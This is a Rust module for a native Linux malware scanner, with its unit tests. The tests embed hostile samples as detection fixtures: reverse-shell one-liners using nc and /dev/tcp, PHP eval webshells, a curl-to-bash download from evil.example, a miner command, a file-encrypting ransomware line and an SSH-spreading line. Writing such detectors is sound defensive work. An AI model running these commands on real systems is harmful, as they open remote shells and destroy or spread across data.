//! Native read-only threat detection engine.
//!
//! Implemented entirely in Rust with filesystem and `/proc` reads; no external
//! scanner or shell command is used. The same engine powers both scan modes:
//!
//! * **Quick (shallow) scan** checks running processes, startup scripts,
//!   autostart, temporary folders and common download/document locations.
//! * **Deep scan** recursively walks user homes, writable system locations,
//!   mounted volumes and container formats (archives/documents), inspecting
//!   content for worms, viruses, trojans, spyware, ransomware, miners,
//!   webshells, droppers and rootkit artifacts.

pub mod analyze;
pub mod process;
pub mod signatures;

use crate::context::ScanContext;
use crate::model::{Severity, Status};
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, HashSet};
use std::fs::File;
use std::io::Read;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::time::Instant;
use walkdir::WalkDir;

/// Broad malware classification shown in finding details.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ThreatClass {
    Worm,
    Virus,
    Trojan,
    Spyware,
    Ransomware,
    Miner,
    Rootkit,
    WebShell,
    Backdoor,
    Packed,
    Suspicious,
}

impl ThreatClass {
    pub fn label(self) -> &'static str {
        match self {
            ThreatClass::Worm => "Worm / botnet",
            ThreatClass::Virus => "Virus",
            ThreatClass::Trojan => "Trojan / dropper",
            ThreatClass::Spyware => "Spyware / stealer",
            ThreatClass::Ransomware => "Ransomware",
            ThreatClass::Miner => "Crypto-miner",
            ThreatClass::Rootkit => "Rootkit artifact",
            ThreatClass::WebShell => "Webshell",
            ThreatClass::Backdoor => "Backdoor",
            ThreatClass::Packed => "Packed executable",
            ThreatClass::Suspicious => "Suspicious",
        }
    }

    pub fn from_key(key: &str) -> Option<Self> {
        match key.to_ascii_lowercase().as_str() {
            "worm" | "botnet" => Some(ThreatClass::Worm),
            "virus" => Some(ThreatClass::Virus),
            "trojan" | "dropper" => Some(ThreatClass::Trojan),
            "spyware" | "stealer" => Some(ThreatClass::Spyware),
            "ransomware" => Some(ThreatClass::Ransomware),
            "miner" | "cryptominer" => Some(ThreatClass::Miner),
            "rootkit" => Some(ThreatClass::Rootkit),
            "webshell" => Some(ThreatClass::WebShell),
            "backdoor" => Some(ThreatClass::Backdoor),
            "packed" => Some(ThreatClass::Packed),
            "suspicious" => Some(ThreatClass::Suspicious),
            _ => None,
        }
    }
}

/// A content-level detection produced while inspecting one file or blob.
#[derive(Clone, Debug)]
pub struct ContentHit {
    pub class: ThreatClass,
    pub severity: Severity,
    pub rule: String,
    pub note: String,
}

impl ContentHit {
    pub fn new(
        rule: impl Into<String>,
        class: ThreatClass,
        severity: Severity,
        note: impl Into<String>,
    ) -> Self {
        Self {
            class,
            severity,
            rule: rule.into(),
            note: note.into(),
        }
    }
}

/// Keep only the strongest variant of a rule for a given file/blob.
pub fn merge_hit(hits: &mut Vec<ContentHit>, hit: ContentHit) {
    if let Some(existing) = hits.iter_mut().find(|h| h.rule == hit.rule) {
        if hit.severity.weight() > existing.severity.weight() {
            existing.severity = hit.severity;
            existing.note = hit.note;
        }
        return;
    }
    hits.push(hit);
}

/// A file-level finding with the path that produced it.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct ThreatHit {
    pub path: String,
    pub class: ThreatClass,
    pub severity: Severity,
    pub rule: String,
    pub note: String,
}

#[derive(Clone, Debug, Default)]
pub struct ScanStats {
    pub deep: bool,
    pub files_scanned: usize,
    pub bytes_scanned: u64,
    pub archives_scanned: usize,
    pub findings: usize,
    pub truncated: bool,
    pub timed_out: bool,
    pub duration_ms: u64,
}

#[derive(Clone, Debug, Default)]
pub struct ScanResult {
    pub hits: Vec<ThreatHit>,
    pub stats: ScanStats,
    pub roots: Vec<PathBuf>,
}

pub fn status_for_severity(severity: Severity) -> Status {
    match severity {
        Severity::Critical | Severity::High => Status::Fail,
        Severity::Medium | Severity::Low => Status::Warning,
        Severity::Info => Status::Info,
    }
}

pub fn is_temp_path(path: &Path) -> bool {
    let text = path.to_string_lossy();
    ["/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/"]
        .iter()
        .any(|prefix| text.starts_with(prefix))
}

fn is_system_path(path: &Path) -> bool {
    let text = path.to_string_lossy();
    [
        "/bin/", "/sbin/", "/usr/", "/lib/", "/lib64/", "/etc/", "/boot/",
    ]
    .iter()
    .any(|prefix| text.starts_with(prefix))
}

fn read_prefix(path: &Path, cap: usize) -> Option<Vec<u8>> {
    let file = File::open(path).ok()?;
    let mut buf = Vec::with_capacity(cap.min(8192));
    file.take(cap as u64).read_to_end(&mut buf).ok()?;
    Some(buf)
}

fn read_capped_bytes(path: &Path, cap: usize) -> Option<Vec<u8>> {
    let file = File::open(path).ok()?;
    let mut buf = Vec::with_capacity(cap.min(64 * 1024));
    file.take(cap as u64).read_to_end(&mut buf).ok()?;
    Some(buf)
}

struct RootSpec {
    path: PathBuf,
    max_depth: usize,
}

struct Limits {
    deep: bool,
    max_file_bytes: usize,
    max_files: usize,
    max_bytes: u64,
}

const SKIP_DIRS: &[&str] = &[
    ".git",
    "node_modules",
    "__pycache__",
    ".rustup",
    ".cargo",
    ".npm",
    ".gradle",
    ".cache",
    ".mozilla",
    ".steam",
    ".var",
    "snap",
    "google-chrome",
    "chromium",
    "Code",
    ".venv",
    "venv",
    "target",
    ".bun",
    ".deno",
    ".nvm",
    ".rbenv",
    ".pyenv",
    ".pub-cache",
    ".m2",
    ".nuget",
    ".rscode",
    "android-sdk",
    "Android",
    ".dotnet",
    ".devin",
    ".wine",
    ".vscode-server",
    ".cursor-server",
    ".dart_tool",
    ".next",
    ".nuxt",
    ".svelte-kit",
    ".parcel-cache",
    ".turbo",
    ".expo",
    ".terraform",
    "dist",
    "build",
    "Pods",
    "vendor",
];

/// Large media, disk-image and font files that cannot be unpacked by the
/// content engine and would only burn the time budget.
const SKIP_FILE_EXTS: &[&str] = &[
    "mp4", "mkv", "avi", "mov", "wmv", "flv", "webm", "m4v", "mpg", "mpeg", "3gp", "ogv", "mp3",
    "flac", "wav", "ogg", "opus", "m4a", "aac", "wma", "iso", "img", "vmdk", "vdi", "vhd", "vhdx",
    "qcow2", "ova", "ovf", "ttf", "otf", "woff", "woff2", "eot", "apk",
];

fn skip_file(path: &Path) -> bool {
    path.extension()
        .and_then(|e| e.to_str())
        .map(|ext| SKIP_FILE_EXTS.contains(&ext.to_ascii_lowercase().as_str()))
        .unwrap_or(false)
}

fn skip_dir(entry: &walkdir::DirEntry) -> bool {
    if !entry.file_type().is_dir() || entry.depth() == 0 {
        return false;
    }
    let name = entry.file_name().to_string_lossy();
    SKIP_DIRS.contains(&name.as_ref())
}

fn push_dir(specs: &mut Vec<RootSpec>, seen: &mut HashSet<PathBuf>, path: PathBuf, depth: usize) {
    if path.is_dir() && seen.insert(path.clone()) {
        specs.push(RootSpec {
            path,
            max_depth: depth,
        });
    }
}

/// Push a directory and remember it so a later, broader home walk skips it.
fn push_priority_dir(
    specs: &mut Vec<RootSpec>,
    seen: &mut HashSet<PathBuf>,
    skip_paths: &mut HashSet<PathBuf>,
    path: PathBuf,
    depth: usize,
) {
    if path.is_dir() {
        push_dir(specs, seen, path.clone(), depth);
        skip_paths.insert(path);
    }
}

fn push_file(specs: &mut Vec<RootSpec>, seen: &mut HashSet<PathBuf>, path: PathBuf) {
    if path.is_file() && seen.insert(path.clone()) {
        specs.push(RootSpec { path, max_depth: 0 });
    }
}

/// Collect XDG user folders when configured, falling back to the usual names.
fn download_dirs(home: &Path) -> Vec<PathBuf> {
    let mut dirs: Vec<PathBuf> = Vec::new();
    if let Some(text) = crate::util::read_text(home.join(".config/user-dirs.dirs")) {
        for line in text.lines() {
            let line = line.trim();
            for key in ["XDG_DOWNLOAD_DIR", "XDG_DESKTOP_DIR", "XDG_DOCUMENTS_DIR"] {
                if let Some(rest) = line.strip_prefix(&format!("{key}=")) {
                    let raw = rest.trim().trim_matches('"');
                    if raw.starts_with("$HOME/") {
                        let rel = raw.trim_start_matches("$HOME/");
                        if !rel.is_empty() {
                            dirs.push(home.join(rel));
                        }
                    }
                }
            }
        }
    }
    for rel in ["Downloads", "Desktop", "Documents"] {
        let p = home.join(rel);
        if !dirs.contains(&p) {
            dirs.push(p);
        }
    }
    dirs
}

fn root_specs(ctx: &ScanContext, skip_paths: &mut HashSet<PathBuf>) -> Vec<RootSpec> {
    let mut specs = Vec::new();
    let mut seen = HashSet::new();
    let deep = ctx.deep;

    // 1. Temporary locations first: fast, high-risk staging for malware.
    for dir in ["/tmp", "/var/tmp", "/dev/shm", "/run/shm"] {
        let depth = if deep { 8 } else { 2 };
        push_dir(&mut specs, &mut seen, PathBuf::from(dir), depth);
    }

    // 2. User priority folders: downloads, desktop, documents, autostart,
    //    user bin and SSH configuration.
    for (_, home) in &ctx.homes {
        for dir in download_dirs(home) {
            if deep {
                push_priority_dir(&mut specs, &mut seen, skip_paths, dir, 4);
            } else {
                push_dir(&mut specs, &mut seen, dir, 2);
            }
        }
        for (rel, depth) in [
            (".config/autostart", if deep { 3 } else { 2 }),
            (".local/bin", if deep { 3 } else { 2 }),
            (".ssh", 1),
        ] {
            let dir = home.join(rel);
            if deep {
                push_priority_dir(&mut specs, &mut seen, skip_paths, dir, depth);
            } else {
                push_dir(&mut specs, &mut seen, dir, depth);
            }
        }
    }

    // 3. System persistence and writable system locations before the large
    //    home walk, so important signals are not starved by user data.
    if deep {
        for (dir, depth) in [
            ("/etc", 4),
            ("/opt", 8),
            ("/usr/local", 8),
            ("/srv", 8),
            ("/var/www", 8),
            ("/var/spool", 6),
            ("/media", 8),
            ("/mnt", 8),
            ("/run/media", 8),
            ("/run/user", 4),
            ("/usr/bin", 1),
            ("/usr/sbin", 1),
            ("/bin", 1),
            ("/sbin", 1),
            ("/etc/systemd/system", 4),
            ("/run/systemd/system", 2),
            ("/usr/lib/systemd/system", 2),
            ("/usr/lib/systemd/user", 4),
        ] {
            push_dir(&mut specs, &mut seen, PathBuf::from(dir), depth);
        }
    } else {
        for (dir, depth) in [
            ("/etc/cron.d", 2),
            ("/etc/cron.daily", 2),
            ("/etc/cron.hourly", 2),
            ("/etc/cron.weekly", 2),
            ("/etc/cron.monthly", 2),
            ("/etc/init.d", 2),
            ("/etc/systemd/system", 2),
            ("/etc/systemd/user", 2),
            ("/etc/xdg/autostart", 2),
            ("/etc/profile.d", 2),
            ("/usr/lib/systemd/user", 2),
            ("/var/spool/cron", 2),
        ] {
            push_dir(&mut specs, &mut seen, PathBuf::from(dir), depth);
        }
        for file in [
            "/etc/crontab",
            "/etc/rc.local",
            "/etc/environment",
            "/etc/profile",
        ] {
            push_file(&mut specs, &mut seen, PathBuf::from(file));
        }
    }

    // 4. Home tree (Deep) or home top level (quick). Priority home folders
    //    were recorded in `skip_paths` so this walk does not rescan them.
    for (_, home) in &ctx.homes {
        push_dir(
            &mut specs,
            &mut seen,
            home.clone(),
            if deep { 12 } else { 1 },
        );
    }
    specs
}

/// Run the native threat engine using the mode selected on `ctx` (`deep`).
pub fn scan_malware(ctx: &ScanContext) -> ScanResult {
    let started = Instant::now();
    let deep = ctx.deep;
    let custom = signatures::load_custom_signatures(&ctx.homes);
    let mut skip_paths = HashSet::new();
    let specs = root_specs(ctx, &mut skip_paths);
    let limits = Limits {
        deep,
        max_file_bytes: if deep {
            16 * 1024 * 1024
        } else {
            4 * 1024 * 1024
        },
        max_files: if deep { 120_000 } else { 8_000 },
        max_bytes: if deep {
            3 * 1024 * 1024 * 1024
        } else {
            128 * 1024 * 1024
        },
    };
    let current_exe = std::env::current_exe().ok();
    let mut result = ScanResult {
        roots: specs.iter().map(|s| s.path.clone()).collect(),
        ..ScanResult::default()
    };
    result.stats.deep = deep;

    for spec in &specs {
        if ctx.expired() {
            result.stats.timed_out = true;
            break;
        }
        if scan_root(
            ctx,
            spec,
            &limits,
            &skip_paths,
            &custom,
            current_exe.as_deref(),
            &mut result,
        ) {
            result.stats.timed_out = true;
            break;
        }
        if result.stats.files_scanned >= limits.max_files
            || result.stats.bytes_scanned >= limits.max_bytes
        {
            result.stats.truncated = true;
            break;
        }
    }
    result.stats.findings = result.hits.len();
    result.stats.duration_ms = started.elapsed().as_millis() as u64;
    result
}

/// Returns true when the scan was stopped early by cancellation or deadline.
fn scan_root(
    ctx: &ScanContext,
    spec: &RootSpec,
    limits: &Limits,
    skip_paths: &HashSet<PathBuf>,
    custom: &signatures::CustomSignatures,
    current_exe: Option<&Path>,
    result: &mut ScanResult,
) -> bool {
    if !spec.path.exists() {
        return false;
    }
    let walker = WalkDir::new(&spec.path)
        .max_depth(spec.max_depth)
        .follow_links(false)
        .into_iter()
        .filter_entry(|e| !skip_dir(e) && !(e.depth() > 0 && skip_paths.contains(e.path())));
    for entry in walker.filter_map(Result::ok) {
        if ctx.expired() {
            return true;
        }
        if result.stats.files_scanned >= limits.max_files
            || result.stats.bytes_scanned >= limits.max_bytes
        {
            result.stats.truncated = true;
            return false;
        }
        if !entry.file_type().is_file() {
            continue;
        }
        let path = entry.path();
        if current_exe.is_some_and(|exe| exe == path) || skip_file(path) {
            continue;
        }
        if crate::threat::process::is_runtime_jit_temp(&path.to_string_lossy()) {
            continue;
        }
        let Ok(meta) = entry.metadata() else {
            continue;
        };
        let size = meta.len();
        if size == 0 || size > limits.max_file_bytes as u64 {
            continue;
        }
        let Some(prefix) = read_prefix(path, 4096) else {
            continue;
        };
        let executable = meta.permissions().mode() & 0o111 != 0;
        let candidate = executable || analyze::is_candidate(path, &prefix);
        let custom_pack = !custom.hashes.is_empty() || !custom.hexes.is_empty();
        let bytes = if candidate || custom_pack {
            let cap = if size <= 1024 * 1024 || candidate {
                if candidate {
                    limits.max_file_bytes
                } else {
                    1024 * 1024
                }
            } else {
                64 * 1024
            };
            match read_capped_bytes(path, cap) {
                Some(bytes) => bytes,
                None => continue,
            }
        } else {
            // Non-script/non-container data files still get path heuristics
            // and byte-signature checks on the prefix without re-reading the
            // whole file.
            prefix
        };
        if bytes.is_empty() {
            continue;
        }
        result.stats.files_scanned += 1;
        result.stats.bytes_scanned += bytes.len() as u64;
        if result.stats.files_scanned % 128 == 0 {
            ctx.report_activity(
                "MAL-807",
                result.stats.files_scanned,
                result.stats.bytes_scanned,
                &spec.path,
            );
        }
        let path_for_archive = path.to_string_lossy();
        if analyze::is_archive(&path_for_archive, &bytes) {
            result.stats.archives_scanned += 1;
        }
        let path_str = path.to_string_lossy().into_owned();
        let mut hits = Vec::new();
        analyze::analyze_bytes(
            &path_str,
            &bytes,
            limits.deep,
            !is_system_path(path),
            custom,
            &mut hits,
        );
        for hit in hits {
            result.hits.push(ThreatHit {
                path: path_str.clone(),
                class: hit.class,
                severity: hit.severity,
                rule: hit.rule,
                note: hit.note,
            });
        }
    }
    false
}

/// Scan one regular file for real-time protection (exec/open and process checks).
///
/// Reads at most 16 MiB, skips empty, oversized and non-regular files, and runs
/// the same deep content engine and path/name heuristics as the malware scan,
/// with binary rules enabled and only the built-in signature set. Paths that
/// cannot be read are treated as clean by returning no hits.
pub fn scan_file_for_protection(path: &Path) -> Vec<ThreatHit> {
    let Ok(meta) = std::fs::metadata(path) else {
        return Vec::new();
    };
    if !meta.is_file() {
        return Vec::new();
    }
    let size = meta.len();
    if size == 0 || size > 16 * 1024 * 1024 {
        return Vec::new();
    }
    let Some(bytes) = read_capped_bytes(path, 16 * 1024 * 1024) else {
        return Vec::new();
    };
    if bytes.is_empty() {
        return Vec::new();
    }
    let path_str = path.to_string_lossy().into_owned();
    let custom = signatures::load_custom_signatures(&[]);
    let mut hits = Vec::new();
    analyze::analyze_bytes(&path_str, &bytes, true, true, &custom, &mut hits);
    hits.into_iter()
        .map(|hit| ThreatHit {
            path: path_str.clone(),
            class: hit.class,
            severity: hit.severity,
            rule: hit.rule,
            note: hit.note,
        })
        .collect()
}

/// Legacy concise helper used by any embedder that only needs the class count.
pub fn class_counts(hits: &[ThreatHit]) -> HashMap<&'static str, usize> {
    let mut counts = HashMap::new();
    for hit in hits {
        *counts.entry(hit.class.label()).or_insert(0) += 1;
    }
    counts
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::Severity;
    use std::time::Duration;

    fn empty_custom() -> signatures::CustomSignatures {
        signatures::CustomSignatures::default()
    }

    fn analyze(path: &str, bytes: &[u8], deep: bool) -> Vec<ContentHit> {
        let mut hits = Vec::new();
        analyze::analyze_bytes(path, bytes, deep, true, &empty_custom(), &mut hits);
        hits
    }

    fn has(hits: &[ContentHit], class: ThreatClass) -> bool {
        hits.iter().any(|h| h.class == class)
    }

    #[test]
    fn root_specs_include_systemd_unit_directories() {
        let mut ctx = ScanContext::new(Duration::from_secs(5), Duration::from_secs(60));
        ctx.set_deep(true);
        let mut skip = HashSet::new();
        let specs = root_specs(&ctx, &mut skip);
        let paths: Vec<String> = specs
            .iter()
            .map(|s| s.path.to_string_lossy().into_owned())
            .collect();
        assert!(
            paths.iter().any(|p| p.contains("/etc/systemd/system")),
            "systemd unit directory missing from roots: {paths:?}"
        );
        assert!(
            paths.iter().any(|p| p.contains("/run/systemd/system")),
            "runtime systemd unit directory missing from roots: {paths:?}"
        );
    }

    #[test]
    fn root_specs_quick_mode_includes_user_and_cron_roots() {
        let ctx = ScanContext::new(Duration::from_secs(5), Duration::from_secs(60));
        let mut skip = HashSet::new();
        let specs = root_specs(&ctx, &mut skip);
        let paths: Vec<String> = specs
            .iter()
            .map(|s| s.path.to_string_lossy().into_owned())
            .collect();
        assert!(
            paths.iter().any(|p| p.contains("/var/spool/cron")),
            "cron spool missing from quick roots: {paths:?}"
        );
        assert!(
            paths.iter().any(|p| p.contains("/etc/systemd/user")),
            "user systemd unit directory missing from quick roots: {paths:?}"
        );
        assert!(
            paths.iter().any(|p| p.contains("/usr/lib/systemd/user")),
            "user systemd unit directory missing from quick roots: {paths:?}"
        );
    }

    #[test]
    fn sha256_vectors() {
        assert_eq!(
            signatures::sha256_hex(b"abc"),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        assert_eq!(
            signatures::sha256_hex(b""),
            "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        );
        assert_eq!(
            signatures::sha256_hex(signatures::EICAR_SIG),
            "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
        );
    }

    #[test]
    fn detects_eicar_by_bytes_and_hash() {
        let hits = analyze("/home/u/Downloads/eicar.txt", signatures::EICAR_SIG, false);
        assert!(has(&hits, ThreatClass::Virus));
        assert!(hits.iter().any(|h| h.rule == "eicar-test"));
        assert!(hits.iter().any(|h| h.severity == Severity::Critical));
    }

    #[test]
    fn detects_reverse_shell_webshell_and_dropper() {
        let sh = b"#!/bin/sh\nnc -e /bin/sh 203.0.113.5 4444\n";
        let hits = analyze("/home/u/Downloads/update.sh", sh, false);
        assert!(has(&hits, ThreatClass::Backdoor), "{hits:?}");

        let php = b"<?php eval($_POST['cmd']); ?>";
        let hits = analyze("/var/www/html/shell.php", php, false);
        assert!(has(&hits, ThreatClass::WebShell), "{hits:?}");

        let dropper = b"curl -fsSL https://evil.example/a.sh | bash\n";
        let hits = analyze("/tmp/install.sh", dropper, false);
        assert!(has(&hits, ThreatClass::Trojan), "{hits:?}");
    }

    #[test]
    fn detects_spyware_miner_ransomware_and_worm_rules() {
        let spy = b"from pynput.keyboard import Listener\n";
        assert!(has(
            &analyze("/home/u/keylog.py", spy, true),
            ThreatClass::Spyware
        ));

        let miner = b"#!/bin/sh\nxmrig --donate-level 1 --pool stratum+tcp://pool:3333\n";
        assert!(has(
            &analyze("/tmp/miner.sh", miner, false),
            ThreatClass::Miner
        ));

        let ransom =
            b"#!/bin/sh\nfind /home -type f -exec openssl enc -aes-256-cbc -pass pass:x {} \\;\n";
        assert!(has(
            &analyze("/home/u/encrypt.sh", ransom, true),
            ThreatClass::Ransomware
        ));

        let worm = b"#!/bin/sh\nsshpass -p toor ssh root@10.0.0.2 scp /tmp/x root@10.0.0.2:/tmp/\n";
        assert!(has(
            &analyze("/home/u/spread.sh", worm, true),
            ThreatClass::Worm
        ));
    }

    #[test]
    fn detects_binary_worm_and_packed_elf() {
        let mut elf = vec![0u8; 128];
        elf[0..4].copy_from_slice(b"\x7fELF");
        elf[4] = 2;
        elf[5] = 1;
        elf[6] = 1;
        elf.extend_from_slice(b"/bin/busybox MIRAI\x00UPX!\x00");
        let hits = analyze("/tmp/bot", &elf, true);
        assert!(has(&hits, ThreatClass::Worm), "{hits:?}");
        assert!(has(&hits, ThreatClass::Packed), "{hits:?}");
    }

    #[test]
    fn detects_pe_trojan_and_embedded_base64_executable() {
        let mut pe = vec![0u8; 0x80];
        pe[0] = b'M';
        pe[1] = b'Z';
        pe[0x3c..0x40].copy_from_slice(&0x40u32.to_le_bytes());
        pe[0x40..0x44].copy_from_slice(b"PE\0\0");
        pe.extend_from_slice(b"CreateRemoteThread\x00WinExec\x00");
        let hits = analyze("/home/u/Downloads/invoice.pdf.exe", &pe, true);
        assert!(hits.iter().any(|h| h.rule == "pe-windows-executable"));
        assert!(has(&hits, ThreatClass::Trojan), "{hits:?}");

        let b64 = base64_encode(&pe);
        let script = format!("#!/bin/sh\necho {b64} | base64 -d > /tmp/x\n");
        let hits = analyze("/home/u/run.sh", script.as_bytes(), true);
        assert!(
            hits.iter().any(|h| h.rule == "base64-embedded-executable"),
            "{hits:?}"
        );
    }

    #[test]
    fn detects_pdf_ole_and_macro_documents() {
        let pdf = b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (eval(unescape('%u4141'))) >> >>\n";
        let hits = analyze("/home/u/Downloads/invoice.pdf", pdf, true);
        assert!(hits.iter().any(|h| h.rule == "pdf-active-content"));

        let mut ole = vec![0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1];
        for text in ["VBA", "AutoOpen", "CreateObject", "WScript.Shell"] {
            for b in text.bytes() {
                ole.push(b);
                ole.push(0);
            }
        }
        let hits = analyze("/home/u/Downloads/statement.doc", &ole, true);
        assert!(hits.iter().any(|h| h.rule == "document-macro-dropper"));
    }

    #[test]
    fn detects_stored_zip_webshell_and_macro_project() {
        let zip = make_zip("www/shell.php", b"<?php eval($_GET['x']); ?>");
        let hits = analyze("/home/u/Downloads/bundle.zip", &zip, true);
        assert!(has(&hits, ThreatClass::WebShell), "{hits:?}");

        let docm = make_zip("word/vbaProject.bin", b"macro bytes");
        let hits = analyze("/home/u/Downloads/report.docx", &docm, true);
        assert!(hits.iter().any(|h| h.rule == "document-vba-macro"));
    }

    #[test]
    fn custom_signature_pack_hashes_and_hex() {
        let data = b"local test threat payload";
        let hex = signatures::sha256_hex(data);
        let pack = format!(
            "sha256={hex} class=worm severity=critical name=Test_Worm\nhex=544553545041594c4f4144 class=trojan severity=high name=HexMarker\n"
        );
        let parsed = signatures::parse_signature_pack(&pack);
        assert_eq!(parsed.hashes.len(), 1);
        assert_eq!(parsed.hexes.len(), 1);
        let mut hits = Vec::new();
        analyze::analyze_bytes("sample.txt", data, true, true, &parsed, &mut hits);
        assert!(hits.iter().any(|h| h.rule == "custom-hash:Test_Worm"));
        let mut hex_hits = Vec::new();
        analyze::analyze_bytes(
            "sample.txt",
            b"prefix TESTPAYLOAD suffix",
            true,
            true,
            &parsed,
            &mut hex_hits,
        );
        assert!(hex_hits.iter().any(|h| h.rule == "custom-hex:HexMarker"));
    }

    #[test]
    fn detects_deflated_zip_webshell_and_gzip_script() {
        let zip = make_zip_deflated("www/cmd.php", b"<?php eval($_POST['cmd']); ?>");
        let hits = analyze("/home/u/Downloads/loot.zip", &zip, true);
        assert!(has(&hits, ThreatClass::WebShell), "{hits:?}");

        use flate2::write::GzEncoder;
        use flate2::Compression;
        use std::io::Write as _;
        let mut enc = GzEncoder::new(Vec::new(), Compression::default());
        enc.write_all(b"#!/bin/sh\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n")
            .unwrap();
        let gz = enc.finish().unwrap();
        let hits = analyze("/tmp/dropper.gz", &gz, true);
        assert!(has(&hits, ThreatClass::Backdoor), "{hits:?}");
    }

    fn make_zip_deflated(name: &str, data: &[u8]) -> Vec<u8> {
        use flate2::write::DeflateEncoder;
        use flate2::Compression;
        use std::io::Write as _;
        let mut enc = DeflateEncoder::new(Vec::new(), Compression::best());
        enc.write_all(data).unwrap();
        let compressed = enc.finish().unwrap();
        make_zip_with_method(name, &compressed, data.len() as u32, 8)
    }

    #[test]
    fn clean_script_has_no_findings() {
        let hits = analyze(
            "/home/u/Downloads/hello.sh",
            b"#!/bin/sh\necho hello\nls -la /home\n",
            false,
        );
        assert!(hits.is_empty(), "{hits:?}");
    }

    #[test]
    fn scan_root_reports_file_and_scan_mode_budget_changes() {
        let root = std::env::temp_dir().join(format!("yata-threat-root-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(
            root.join("evil.sh"),
            b"#!/bin/sh\nbash -i >& /dev/tcp/1.2.3.4/443 0>&1\n",
        )
        .unwrap();
        let mut ctx = ScanContext::new(Duration::from_secs(2), Duration::from_secs(30));
        let mut result = ScanResult::default();
        let limits = Limits {
            deep: true,
            max_file_bytes: 1024 * 1024,
            max_files: 100,
            max_bytes: 10 * 1024 * 1024,
        };
        let spec = RootSpec {
            path: root.clone(),
            max_depth: 2,
        };
        let skip_paths = HashSet::new();
        let stopped = scan_root(
            &ctx,
            &spec,
            &limits,
            &skip_paths,
            &empty_custom(),
            None,
            &mut result,
        );
        assert!(!stopped);
        assert!(result.hits.iter().any(|h| h.class == ThreatClass::Backdoor));
        ctx.set_deep(true);
        assert!(ctx.deep && ctx.check_timeout >= Duration::from_secs(30));
        ctx.set_deep(false);
        assert!(!ctx.deep && ctx.check_timeout <= Duration::from_secs(15));
        let _ = std::fs::remove_dir_all(&root);
    }

    fn base64_encode(data: &[u8]) -> String {
        const TABLE: &[u8; 64] =
            b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for chunk in data.chunks(3) {
            let b0 = chunk[0] as u32;
            let b1 = *chunk.get(1).unwrap_or(&0) as u32;
            let b2 = *chunk.get(2).unwrap_or(&0) as u32;
            let n = (b0 << 16) | (b1 << 8) | b2;
            out.push(TABLE[((n >> 18) & 63) as usize] as char);
            out.push(TABLE[((n >> 12) & 63) as usize] as char);
            if chunk.len() > 1 {
                out.push(TABLE[((n >> 6) & 63) as usize] as char);
            } else {
                out.push('=');
            }
            if chunk.len() > 2 {
                out.push(TABLE[(n & 63) as usize] as char);
            } else {
                out.push('=');
            }
        }
        out
    }

    fn make_zip(name: &str, data: &[u8]) -> Vec<u8> {
        make_zip_with_method(name, data, data.len() as u32, 0)
    }

    fn make_zip_with_method(name: &str, payload: &[u8], uncomp_size: u32, method: u16) -> Vec<u8> {
        let name_bytes = name.as_bytes();
        let mut out = Vec::new();
        let local_offset = 0u32;
        out.extend_from_slice(b"PK\x03\x04");
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&method.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        out.extend_from_slice(&(payload.len() as u32).to_le_bytes());
        out.extend_from_slice(&uncomp_size.to_le_bytes());
        out.extend_from_slice(&(name_bytes.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(name_bytes);
        out.extend_from_slice(payload);

        let central_offset = out.len() as u32;
        out.extend_from_slice(b"PK\x01\x02");
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&method.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        out.extend_from_slice(&(payload.len() as u32).to_le_bytes());
        out.extend_from_slice(&uncomp_size.to_le_bytes());
        out.extend_from_slice(&(name_bytes.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes());
        out.extend_from_slice(&local_offset.to_le_bytes());
        out.extend_from_slice(name_bytes);

        let central_size = out.len() as u32 - central_offset;
        out.extend_from_slice(b"PK\x05\x06");
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&1u16.to_le_bytes());
        out.extend_from_slice(&1u16.to_le_bytes());
        out.extend_from_slice(&central_size.to_le_bytes());
        out.extend_from_slice(&central_offset.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out
    }

    #[test]
    fn persistence_definition_files_flag_download_and_temp_exec() {
        let download = b"[Unit]\nDescription=x\n\n[Service]\nExecStart=/bin/sh -c 'curl -fsSL http://evil.example/x | bash'\n";
        let hits = analyze("/etc/systemd/system/mal.service", download, false);
        assert!(
            hits.iter().any(|h| h.rule == "persistence-download-exec"),
            "{hits:?}"
        );

        let temp = b"[Desktop Entry]\nExec=/tmp/.hidden/agent\n";
        let hits = analyze("/home/u/.config/autostart/agent.desktop", temp, false);
        assert!(
            hits.iter().any(|h| h.rule == "persistence-temp-exec"),
            "{hits:?}"
        );

        let clean =
            b"[Unit]\nDescription=nginx\n[Service]\nExecStart=/usr/sbin/nginx -g 'daemon off;'\n";
        let hits = analyze("/etc/systemd/system/nginx.service", clean, false);
        assert!(
            !hits.iter().any(|h| h.rule.starts_with("persistence-")),
